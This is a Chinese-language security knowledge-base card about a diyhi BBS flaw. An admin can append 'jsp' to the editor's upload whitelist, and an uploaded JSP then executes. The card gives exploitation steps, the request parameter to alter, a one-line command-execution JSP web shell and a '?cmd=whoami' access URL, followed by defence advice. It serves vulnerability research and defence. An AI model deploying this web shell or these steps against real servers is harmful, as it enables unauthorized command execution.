---
id: web-java-component-diyhi-bbs-fileformat-setting-jsp-getshell
title: diyhi BBS 后台话题编辑器 fileFormat 白名单可追加 jsp：配置写入 systemsetting 表而界面回显 properties 默认值，前台附件上传 JSP 解析 getshell
type: scenario
domain: web
path: web/java/component
technique: diyhi-bbs-admin-fileformat-config-jsp-upload-getshell
tags:
- java
- bbs
- diyhi
- file-upload
- whitelist
- admin
- jsp
- getshell
- configuration
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1228
  verified_at: '2026-12-14T07:18:10+08:00'
  notes: 已对照原文与全部17张图核对：普通用户上传jsp被拒、admin后台系统设置话题编辑器保存抓包、topicEditorTagObject.fileFormat列表追加jsp、上传2.jsp成功并访问?cmd=whoami回显、SystemSettingManageAction GET从FileManage.readRichTextAllowFileUploadFormat读取richText.properties、POST edit经SettingServiceBean.updateSystemSetting入库并@CacheEvict清缓存、phpMyAdmin中systemsetting表topicEditorTag含jsp列表，均与卡片一致；原文未标注版本故未设affected_versions；无source字段；未执行文中请求
url: /docs/web/java/component/web-java-component-diyhi-bbs-fileformat-setting-jsp-getshell/
draft: false
kb_aliases:
- diyhi bbs getshell
- fileFormat 白名单追加 jsp
- 话题编辑器上传格式
- systemsetting 表配置
- 上传 jsp 解析
- 后台配置双源不一致
---

# 一句话结论

diyhi BBS 后台「系统设置 → 基本设置 → 话题编辑器」的允许上传文件格式列表可被管理员直接追加 `jsp`：保存请求把整个 `topicEditorTagObject.fileFormat` 列表写入 `systemsetting` 表并清缓存，前台附件上传随即放行 `.jsp`，文件落到 Web 目录被 Tomcat 解析执行；而设置页刷新时读取的是 `richText.properties` 默认值而非数据库，界面看起来"没改成功"，实际已生效，必须以真实上传验证。

# 原理

- **配置即权限**：上传校验读取的是系统设置中的扩展名列表（`systemsetting` 表，`topicEditorTag` 等 JSON 字段），后台保存接口 `SystemSettingManageAction` 的 POST `edit` 调用 `settingService.updateSystemSetting(formbean)` 整串覆盖入库，并对 `settingServiceBean_cache` 做 `@CacheEvict` 清缓存；追加一个 `jsp` 不会触发任何危险后缀二次校验。
- **双源不一致导致"假失败"**：同一页面的 GET `edit` 通过 `FileManage.readRichTextAllowFileUploadFormat()` 从类路径 `richText.properties` 读取展示用的格式列表，而保存写入的是数据库；刷新后界面仍显示 properties 默认值，给人"修改没成功"的错觉，实际上传校验已按数据库新值放行。
- **落地执行**：上传的 `2.jsp` 保存到 `/file/topic/<日期>/file/<随机名>.jsp`，Web 服务器按后缀交给 JSP 容器解析，直接执行。

# 触发条件

- 攻击者已取得后台管理员会话（弱口令、越权、SQL 注入伪造管理员等）。
- 后台话题编辑器/附件上传功能开启，保存接口无危险扩展名黑名单校验。
- 上传目录位于 Web 根内且 JSP 由容器解析；`jsp` 不在默认 `fileFormat` 列表中（否则前台普通用户可直接传）。

# 利用步骤

1. 以 admin 登录后台，进入「系统设置 → 基本设置 → 话题编辑器」，点击保存并抓包（`POST /control/systemSetting/manage/edit.htm`）。
2. 在 `topicEditorTagObject.fileFormat` 的列表参数中追加 `jsp`（或直接追加 `fileFormat=jsp` 参数），提交保存；如有多级缓存可再触发一次保存/清理。
3. 不要以刷新后的界面为准（界面读 properties 默认值），直接用普通用户账号在前台发帖编辑器上传 `2.jsp`。
4. 上传成功后在弹窗/响应中拿到相对路径（如 `file/topic/2019-12-28/file/9e19...jsp`），访问 `...?cmd=whoami` 验证命令执行。

# PoC

保存请求中的关键参数（表单其余字段保持原样）：

```
...&topicEditorTagObject.fileFormat=mp4&topicEditorTagObject.fileFormat=avi&...&topicEditorTagObject.fileFormat=jsp&...
```

最小 JSP：

```jsp
<% Runtime.getRuntime().exec(request.getParameter("cmd")); %>
```

访问：`http://target/file/topic/<date>/file/<name>.jsp?cmd=whoami`。

# 变体与关联

- 同类「后台配置上传白名单扩容」的通用手法与 PHP 版 PoC：[[web-generic-file-upload-admin-upload-type-setting-append-php]]；本卡的差异是 Java/JSP 环境与配置双源（properties 展示、DB 校验）造成的假失败现象。
- 若拿不到后台，可关注同一配置的越权修改接口或其他能写 `systemsetting` 表的注入点（如 SQL 注入）间接扩白名单。

# 检测与防御

- 保存上传格式时服务端做危险后缀黑名单/白名单枚举校验（禁止 jsp/jspx/php 等可执行类型进入配置），并在上传侧再次校验。
- 展示与校验使用同一配置源（统一从 DB 读取或统一从配置文件读取），避免双源不一致造成误导与遗漏。
- 上传目录禁止脚本解析（Tomcat 侧对 upload 目录关闭 JSP Servlet 映射），文件重命名并校验内容。
- 审计 `systemsetting` 表 fileFormat 类字段的非预期变更；后台敏感设置变更加二次确认与审计日志。
